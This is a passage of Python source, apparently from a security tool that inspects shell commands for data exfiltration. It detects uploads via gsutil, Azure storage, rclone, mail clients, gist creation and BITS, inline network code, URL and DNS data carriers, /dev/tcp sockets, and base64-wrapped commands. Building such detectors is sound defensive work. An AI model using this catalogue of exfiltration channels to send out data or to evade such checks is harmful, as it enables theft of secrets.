        elif prog in ("gsutil", "gcloud") and plain and plain[-1].startswith("gs://") and {"cp", "mv", "rsync"} & set(low):
            why = "upload to Google Cloud Storage"
            seg_hosts.append(plain[-1].split("/")[2] + ".gs")
        elif prog == "az" and low[:2] == ["storage", "blob"] and "upload" in " ".join(low[2:4]):
            why = "upload to Azure Storage"
        elif prog == "rclone" and low[:1] and low[0] in ("copy", "copyto", "sync", "move", "moveto") and len(plain) > 2 \
                and re.match(r"^[\w.-]{2,}:", plain[-1]):
            why = "rclone to a remote"
        elif prog in ("mail", "mailx", "sendmail", "msmtp", "mutt"):
            why = "email"
        elif prog == "gh" and args[:2] == ["gist", "create"]:
            why = "gist upload"
            seg_hosts.append("gist.github.com")
        elif prog == "start-bitstransfer" and _value(args, "transfertype").lower() == "upload":
            why = "BITS upload"
        elif prog == "bitsadmin" and "/upload" in low:
            why = "BITS upload"
        elif prog in _CODE_RUNNERS and _INLINE_NET.search(" ".join(args)):
            why = f"network code run through {prog}"
        for h in seg_hosts:
            h = h.lower()
            if h and h not in facts.hosts:
                facts.hosts.append(h)
        if why and not (seg_hosts and all(is_local(h) for h in seg_hosts)):
            facts.sends.append(why)
            facts.send_hosts.extend(h.lower() for h in seg_hosts if h.lower() not in facts.send_hosts and not is_local(h))

    # Sends that are not one program with arguments
    remote_hosts = [h for h in [*facts.hosts, *sorted(ips_in(command))] if not is_local(h)]
    for rx, why in _DOTNET_SENDS:
        if rx.search(command) and why not in facts.sends:
            facts.sends.append(why)
            facts.send_hosts.extend(h for h in remote_hosts if h not in facts.send_hosts)
    if interpreter and not facts.sends and _INLINE_NET.search(command):
        facts.sends.append("network code given to an interpreter")       # a script on standard input, for one
        facts.send_hosts.extend(h for h in remote_hosts if h not in facts.send_hosts)
    if not facts.sends and _URL_CARRIER.search(command):
        facts.sends.append("data put into the address of a request")
        facts.send_hosts.extend(h for h in remote_hosts if h not in facts.send_hosts)
    m = _DNS_CARRIER.search(command)
    if m:
        facts.sends.append("a DNS lookup of a name put together from data")
        facts.hosts.extend(h for h in [m.group(1).lower()] if h not in facts.hosts)
        facts.send_hosts.extend(h for h in [m.group(1).lower()] if h not in facts.send_hosts)
    if not facts.sends and re.search(r"/dev/(tcp|udp)/", command):
        facts.sends.append("raw socket through /dev/tcp")

    # Open up what the command wraps, and read it the same way
    if _depth < _MAX_NESTING:
        for m in _SUBSTITUTION.finditer(command):
            nested.append((m.group(1) or m.group(2) or "", shell))
        if not windows:
            nested.extend((inner, shell) for inner in _BACKTICKS.findall(command))
            nested.extend((_decode(b64, "utf-8"), "bash") for b64 in _BASE64_TO_SHELL.findall(command))
        for text, inner_shell in [(t, s) for t, s in nested if t.strip() and t != command][:_MAX_NESTED]:
            _merge(facts, analyse(text, inner_shell, {**known_remotes, **facts.remotes}, _depth + 1))
    return facts


def _merge(facts: CommandFacts, inner: CommandFacts) -> None:
    facts.pipe_to_shell = facts.pipe_to_shell or inner.pipe_to_shell
    facts.dumps_env = facts.dumps_env or inner.dumps_env
    facts.remotes.update(inner.remotes)
    for name in ("programs", "hosts", "sends", "send_hosts", "destructive", "tokens", "written"):
        mine = getattr(facts, name)
        mine.extend(x for x in getattr(inner, name) if x not in mine)
